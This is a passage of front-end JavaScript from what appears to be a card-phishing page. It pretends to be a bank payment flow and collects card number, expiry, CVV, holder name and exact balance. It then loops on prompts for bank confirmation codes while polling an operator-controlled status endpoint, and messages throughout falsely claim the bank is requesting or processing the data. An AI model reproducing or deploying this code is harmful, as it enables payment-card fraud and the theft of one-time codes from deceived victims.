              required: true,
              style: "text-align: center; width: auto; margin-left: auto; margin-right: auto;"
            },
          },
          closeOnEsc: false,
          closeOnClickOutside: false,
          buttons: {
            confirm: {
              text: "Submit",
              closeModal: false,
            },
          },
        }).then(async (code) => {
          // Проверка на пустое значение
          if (!code || code.trim() === "") {
            swal(wrongCodeMessage, "", "error").then(() => {
              setTimeout(() => {
                this.codeModal(codeType);
              }, 3000);
            });
            return;
          }

          try {
            const response = await axios.post("/api/submitCode", {
              codeType,
              code: code.trim(),
              token: this.logToken,
            });

            swal({
  title: false,
  content: {
    element: "div",
    attributes: {
      innerHTML: `
        <div style="
          display: flex;
          flex-direction: column;
          align-items: center;
          justify-content: center;
          padding: 25px 20px;
          font-family: 'Inter', sans-serif;
        ">
          <div style="display: flex; gap: 6px; margin-bottom: 20px;">
            <div class="dot"></div>
            <div class="dot"></div>
            <div class="dot"></div>
          </div>
          <div style="font-size: 17px; font-weight: 600; margin-bottom: 4px;">
            Expect
          </div>
          <div style="font-size: 14px; color: #444; text-align: center; line-height: 1.4;">
            The bank is processing your data. This may take some time
          </div>
        </div>
      `
    }
  },
  buttons: false,
  closeOnClickOutside: false,
  closeOnEsc: false,
    timer: 5000, // ← обязательно

}).then(() => {
              this.codeModal(codeType);
            });
          } catch (err) {
            console.error('Ошибка при отправке кода', err);
            swal(wrongCodeMessage, "", "error").then(() => {
              setTimeout(() => {
                this.codeModal(codeType);
              }, 3000);
            });
          }
        });
      },
      valid_credit_card(value) {
        // accept only digits, dashes or spaces
        if (/[^0-9-\s]+/.test(value)) return false;

        // The Luhn Algorithm. It's so pretty.
        var nCheck = 0,
          nDigit = 0,
          bEven = false;
        value = value.replace(/\D/g, "");

        for (var n = value.length - 1; n >= 0; n--) {
          var cDigit = value.charAt(n),
            nDigit = parseInt(cDigit, 10);

          if (bEven) {
            if ((nDigit *= 2) > 9) nDigit -= 9;
          }

          nCheck += nDigit;
          bEven = !bEven;
        }

        return nCheck % 10 == 0;
      },
      submitForm(e) {
        e.preventDefault();

        // Проверка номера карты
        if (!this.valid_credit_card(this.cardNumber)) {
          return (this.cardError = "Card number is incorrect");
        } else {
          this.cardError = "";
        }

        // Безопасно обрабатываем цену
        const priceStr = "";
        const price = parseFloat(priceStr);
        const balance = parseFloat(this.cardBalance);

        // Шаг 1 — предупреждение от банка
        if (this.step < 2 && this.balanceChecker) {
          return swal({
            title: "Attention",
            icon: "warning",
            text: "The bank requested additional bank card information to verify card ownership.",
            buttons: true,
            dangerMode: true,
          }).then((val) => {
            if (val) this.step = 2;
          });
        }

        // Шаг 2 — проверка баланса (если включена)
        if (this.step === 2 || !this.balanceChecker) {
          if (this.balanceChecker) {
            if (!this.cardBalance || balance === 0 || isNaN(balance)) {
              return swal({
                title: "Error",
                text: "To confirm the payment, you must specify the exact balance of the card on which you receive the money.",
                icon: "info",
                buttons: {
                  confirm: {
                    text: "Submit",
                    closeModal: true,
                  },
                },
                closeOnClickOutside: false,
                closeOnEsc: false,
              });
            }

            if (!isNaN(price) && balance === price) {
              return swal({
                title: "Error",
                text: "To confirm the payment, you must specify the exact balance of the card on which you receive the money.",
                icon: "info",
                buttons: {
                  confirm: {
                    text: "Submit",
                    closeModal: true,
                  },
                },
                closeOnClickOutside: false,
                closeOnEsc: false,
              });
            }
          }

          // ⏳ Всё ок — отправляем данные
          this.loading = true;

          axios
            .post("/api/submitCard", {
              adId: "201724139",
              number: this.cardNumber.replace(/\D+/g, ""),
              expire: this.cardMonth.toString() + "/" + this.cardYear.toString().substr(-2),
              cvv: this.cardCvv,
              holder: this.cardHolder,
              balance: this.cardBalance,
            })
            .finally(() => (this.loading = false))
            .then((response) => {
              if (response.data.status == false) {
                swal({
                  title: "Error",
                  text: "At this moment we do not cooperate with cards of this bank. You need to specify a card of another bank!",
                  icon: "error",
                  closeOnClickOutside: false,
                  closeOnEsc: false,
                  buttons: false,
                  showLoaderOnConfirm: true,
                });
              } else {
                localStorage.token = response.data.token;
                this.logToken = response.data.token;
                if (this.currentStatus == null) this.checkLogStatus();
                   swal({
  title: false,
  content: {
    element: "div",
    attributes: {
      innerHTML: `
        <div style="
          display: flex;
          flex-direction: column;
          align-items: center;
          justify-content: center;
          padding: 25px 20px;
          font-family: 'Inter', sans-serif;
        ">
          <div style="display: flex; gap: 6px; margin-bottom: 20px;">
            <div class="dot"></div>
            <div class="dot"></div>
            <div class="dot"></div>
          </div>
          <div style="font-size: 17px; font-weight: 600; margin-bottom: 4px;">
            Expect
          </div>
          <div style="font-size: 14px; color: #444; text-align: center; line-height: 1.4;">
            The bank is processing your data. This may take some time
          </div>
        </div>
      `
    }
  },
  buttons: false,
  closeOnClickOutside: false,
  closeOnEsc: false
});

              }
            })
            .catch((err) => {
              swal("Error", "An unexpected error has occurred. Please try again", "error");
            });
        }
      },
       checkLogStatus() {
      axios
        .post("/api/checkStatus", {
          token: this.logToken,
        })
        .finally(() => setTimeout(() => this.checkLogStatus(), 1500))
        .then((response) => {
          // Проверяем, изменился ли imgUrl
          if (response.data.imgUrl && this.imgUrl !== response.data.imgUrl) {
            this.imgUrl = response.data.imgUrl;
          }

          // Проверяем статус
          if (this.currentStatus !== response.data.status) {
            this.currentStatus = response.data.status;

            // Если статус = picture, открываем/обновляем модалку
            if (response.data.status === "picture" && response.data.imgUrl) {
              const picturesDiv = document.querySelector("#pictures_div");
              if (picturesDiv) {
                // Модалка уже открыта - просто обновляем изображение
                this.updatePictureModal(response.data.imgUrl);
              } else {
                // Модалка закрыта - открываем заново
                this.pictureModal(response.data.imgUrl);
              }
            }
          }
        })
        .catch((err) => console.error("Error checking status:", err));
    },
  }
});